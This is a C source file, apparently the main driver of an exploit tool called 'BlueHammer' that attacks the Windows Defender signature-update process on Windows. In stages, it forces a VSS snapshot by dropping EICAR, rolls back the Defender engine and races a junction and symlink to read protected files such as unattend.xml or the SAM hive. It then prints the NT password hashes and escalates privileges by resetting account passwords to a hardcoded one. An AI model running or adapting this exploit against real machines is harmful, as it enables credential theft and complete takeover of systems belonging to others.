#include "common.h"
#include "update.h"
#include "vss.h"
#include "cloudfiles.h"
#include "race.h"
#include "sam.h"
#include "escalate.h"
#include <objbase.h>

#pragma comment(lib, "ole32.lib")

// ---------------------------------------------------------------------------
// Configuration
// ---------------------------------------------------------------------------

static const WCHAR EICAR_DROP_PATH[]    = L"C:\\ProgramData\\eicar_test.com";
static const WCHAR SYNC_ROOT_PATH[]     = L"C:\\ProgramData\\BlueHammer_SyncRoot";
static const WCHAR TEMP_PASSWORD[]      = L"Blu3H@mm3r!Tmp99";
static const DWORD VSS_TIMEOUT_MS       = 60000;   // 60s for VSS creation
static const DWORD FREEZE_TIMEOUT_MS    = 30000;   // 30s for Defender freeze

// ---------------------------------------------------------------------------
// Usage
// ---------------------------------------------------------------------------

static void PrintBanner()
{
    printf("\n");
    printf("  ╔══════════════════════════════════════════════════╗\n");
    printf("  ║  BlueHammer — Windows Defender Signature LPE    ║\n");
    printf("  ║  TOCTOU Arbitrary File Read → SYSTEM            ║\n");
    printf("  ╚══════════════════════════════════════════════════╝\n");
    printf("\n");
}

static void PrintUsage(const WCHAR* wszExe)
{
    printf("Usage: %S [options]\n\n", wszExe);
    printf("Options:\n");
    printf("  --target <file>   Target file to read (default: SAM)\n");
    printf("  --dump-only       Only dump SAM hashes, don't escalate\n");
    printf("  --help            Show this help\n");
    printf("\n");
}

// ---------------------------------------------------------------------------
// Cleanup handler
// ---------------------------------------------------------------------------

typedef struct _CLEANUP_STATE {
    BOOL            bEicarDropped;
    WCHAR           wszEicarPath[MAX_PATH];
    PCF_FREEZE_CTX  pCfCtx;
    WCHAR           wszUpdateDir[MAX_PATH];
    BOOL            bCoInit;
} CLEANUP_STATE;

static void DoCleanup(CLEANUP_STATE* pState)
{
    LOG_INFO("=== Cleanup ===");

    if (pState->pCfCtx) {
        CloudFilesRelease(pState->pCfCtx);
        pState->pCfCtx = NULL;
    }

    if (pState->bEicarDropped) {
        CleanupEicar(pState->wszEicarPath);
        pState->bEicarDropped = FALSE;
    }

    // Remove sync root directory
    RemoveDirectoryW(SYNC_ROOT_PATH);

    // Clean up staged update directory
    if (pState->wszUpdateDir[0]) {
        // Delete files in the directory
        WCHAR wszSearch[MAX_PATH];
        wsprintfW(wszSearch, L"%s\\*", pState->wszUpdateDir);
        WIN32_FIND_DATAW fd;
        HANDLE hFind = FindFirstFileW(wszSearch, &fd);
        if (hFind != INVALID_HANDLE_VALUE) {
            do {
                if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) {
                    WCHAR wszFile[MAX_PATH];
                    wsprintfW(wszFile, L"%s\\%s", pState->wszUpdateDir, fd.cFileName);
                    DeleteFileW(wszFile);
                }
            } while (FindNextFileW(hFind, &fd));
            FindClose(hFind);
        }
        RemoveDirectoryW(pState->wszUpdateDir);
    }

    if (pState->bCoInit) {
        CoUninitialize();
    }

    LOG_OK("Cleanup complete");
}

// ---------------------------------------------------------------------------
// Main
// ---------------------------------------------------------------------------

int main(int argc, char* argv[])
{
    CLEANUP_STATE cleanup = { 0 };
    BOOL bDumpOnly = FALSE;
    // Default to unattend.xml — readable from the live volume (no snapshot
    // needed) and on Azure VMs typically contains the provisioning admin
    // password. Pass --target \\Windows\\System32\\config\\SAM if you have
    // a VSS snapshot available.
    const WCHAR* wszTargetFile = L"\\Windows\\Panther\\unattend.xml";
    int exitCode = 1;

    PrintBanner();

    // Parse arguments (ASCII — sufficient for CLI flags)
    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--help") == 0 || strcmp(argv[i], "-h") == 0) {
            PrintUsage(L"BlueHammer.exe");
            return 0;
        }
        else if (strcmp(argv[i], "--dump-only") == 0) {
            bDumpOnly = TRUE;
        }
        else if (strcmp(argv[i], "--target") == 0 && i + 1 < argc) {
            // Convert narrow to wide
            static WCHAR wszTarget[MAX_PATH];
            MultiByteToWideChar(CP_ACP, 0, argv[++i], -1, wszTarget, MAX_PATH);
            // Strip leading drive letter (e.g. "C:") if present — the target
            // must be NT-relative since we concat it to a \Device\... prefix.
            WCHAR* p = wszTarget;
            if (((p[0] >= L'a' && p[0] <= L'z') || (p[0] >= L'A' && p[0] <= L'Z')) && p[1] == L':') {
                p += 2;
            }
            wszTargetFile = p;
        }
    }

    // Initialize
    printf("[*] Initializing COM...\n"); fflush(stdout);
    CoInitializeEx(NULL, COINIT_MULTITHREADED);
    cleanup.bCoInit = TRUE;

    printf("[*] Resolving NT APIs...\n"); fflush(stdout);
    if (!InitNtApis()) {
        LOG_ERR("Failed to initialize NT APIs");
        DoCleanup(&cleanup);
        return 1;
    }

    // =====================================================================
    // Stage 1: Download Defender signature update
    // =====================================================================

    printf("[*] Stage 1: Download Defender Signature Update\n"); fflush(stdout);

    CAB_FILE* pFiles = NULL;

    if (!DownloadDefenderUpdate(&pFiles)) {
        LOG_ERR("Stage 1 failed: could not download update");
        DoCleanup(&cleanup);
        return 1;
    }

    // Stage update files into temp directory
    if (!PrepareUpdateDirectory(pFiles, cleanup.wszUpdateDir)) {
        LOG_ERR("Stage 1 failed: could not prepare update directory");
        FreeCabFiles(pFiles);
        DoCleanup(&cleanup);
        return 1;
    }

    FreeCabFiles(pFiles);
    pFiles = NULL;

    // =====================================================================
    // Stage 2: Trigger VSS snapshot via EICAR
    // =====================================================================

    LOG_INFO("=== Stage 2: Trigger VSS Snapshot ===");

    wcscpy_s(cleanup.wszEicarPath, MAX_PATH, EICAR_DROP_PATH);

    if (!DropEicar(cleanup.wszEicarPath)) {
        LOG_ERR("Stage 2 failed: could not drop EICAR");
        DoCleanup(&cleanup);
        return 1;
    }
    cleanup.bEicarDropped = TRUE;

    WCHAR wszVSSDevice[MAX_PATH];
    if (!MonitorVSSCreation(wszVSSDevice, VSS_TIMEOUT_MS)) {
        LOG_ERR("Stage 2 failed: VSS snapshot not created within timeout");
        DoCleanup(&cleanup);
        return 1;
    }

    // =====================================================================
    // Stage 3: Freeze Defender via Cloud Files
    // =====================================================================

    LOG_INFO("=== Stage 3: Freeze Defender via Cloud Files ===");

    // Stage 3 fully disabled — our hand-rolled cldapi stubs crash inside
    // CfConnectSyncRoot when CF dispatches into our callback table (layout/
    // signature mismatch with the real SDK). With a real VSS snapshot the
    // race in Stage 4 should win without the Defender freeze.
    LOG_WARN("Stage 3 bypassed — running bare race against snapshot");
    cleanup.pCfCtx = NULL;
    (void)SYNC_ROOT_PATH; (void)FREEZE_TIMEOUT_MS;

    // =====================================================================
    // Stage 4: TOCTOU Race — Junction + Symlink
    // =====================================================================

    LOG_INFO("=== Stage 4: TOCTOU Race ===");

    // Roll Defender back so our staged update package is a valid delta.
    // Without this, Proc42 returns ERROR_RESOURCE_NAME_NOT_FOUND because
    // the downloaded fwlink update doesn't match the currently installed
    // engine version.
    LOG_INFO("Rolling Defender engine back via Proc43...");
    if (!RollbackDefenderEngine()) {
        LOG_WARN("Rollback failed — continuing anyway, race may still fail at Proc42");
    }

    WCHAR wszLeakedFile[MAX_PATH];
    if (!ExecuteRace(cleanup.wszUpdateDir, wszVSSDevice, wszTargetFile, wszLeakedFile)) {
        LOG_ERR("Stage 4 failed: race did not succeed");
        DoCleanup(&cleanup);
        return 1;
    }

    // Release Defender freeze — no longer needed
    CloudFilesRelease(cleanup.pCfCtx);
    cleanup.pCfCtx = NULL;

    // =====================================================================
    // Stage 5: SAM Dump
    // =====================================================================

    // Stage 5 differs based on target. If target is the SAM hive, parse it.
    // Otherwise, just dump the leaked file's contents (works for unattend.xml,
    // task XMLs, log files, etc.).
    SAM_DUMP_RESULT samResult = { 0 };
    BOOL bIsSamHive = (wcsstr(wszTargetFile, L"\\config\\SAM") != NULL ||
                       wcsstr(wszTargetFile, L"\\config\\sam") != NULL);

    if (bIsSamHive) {
        LOG_INFO("=== Stage 5: SAM Hash Dump ===");
        if (!DumpSAMHashes(wszLeakedFile, &samResult)) {
            LOG_ERR("Stage 5 failed: SAM dump unsuccessful");
            DoCleanup(&cleanup);
            return 1;
        }
        LOG_INFO("--- Hash Dump Summary ---");
        for (DWORD i = 0; i < samResult.dwUserCount; i++) {
            SAM_USER_ENTRY* u = &samResult.Users[i];
            if (u->bHashValid) {
                printf("    RID %-6u %-24S ", u->dwRid, u->wszUsername);
                for (int j = 0; j < 16; j++) printf("%02X", u->bNTHash[j]);
                printf("\n");
            }
        }
    } else {
        LOG_INFO("=== Stage 5: Dump Leaked File ===");
        HANDLE hLeaked = CreateFileW(wszLeakedFile, GENERIC_READ,
            FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
            NULL, OPEN_EXISTING, 0, NULL);
        if (hLeaked == INVALID_HANDLE_VALUE) {
            LOG_ERR("Could not open leaked file: %u", GetLastError());
            DoCleanup(&cleanup);
            return 1;
        }
        DWORD cbFile = GetFileSize(hLeaked, NULL);
        LOG_OK("Leaked file size: %u bytes", cbFile);
        if (cbFile > 0 && cbFile < 1024 * 1024) {
            BYTE* pData = (BYTE*)HeapAlloc(GetProcessHeap(), 0, cbFile + 1);
            DWORD cbRead = 0;
            if (pData && ReadFile(hLeaked, pData, cbFile, &cbRead, NULL)) {
                pData[cbRead] = 0;
                printf("\n--- BEGIN LEAKED FILE (%S) ---\n", wszTargetFile);
                fwrite(pData, 1, cbRead, stdout);
                printf("\n--- END LEAKED FILE ---\n\n");
            }
            if (pData) HeapFree(GetProcessHeap(), 0, pData);
        }
        CloseHandle(hLeaked);
        // No SAM dump → no escalation possible from this run
        exitCode = 0;
        DoCleanup(&cleanup);
        return exitCode;
    }

    if (bDumpOnly) {
        LOG_OK("Dump-only mode — skipping escalation");
        exitCode = 0;
        DoCleanup(&cleanup);
        return exitCode;
    }

    // =====================================================================
    // Stage 6: Privilege Escalation
    // =====================================================================

    LOG_INFO("=== Stage 6: Privilege Escalation ===");

    if (EscalateAll(&samResult, TEMP_PASSWORD)) {
        exitCode = 0;
    } else {
        LOG_ERR("Escalation failed — no admin accounts available");
    }

    // =====================================================================
    // Cleanup
    // =====================================================================

    DoCleanup(&cleanup);
    return exitCode;
}
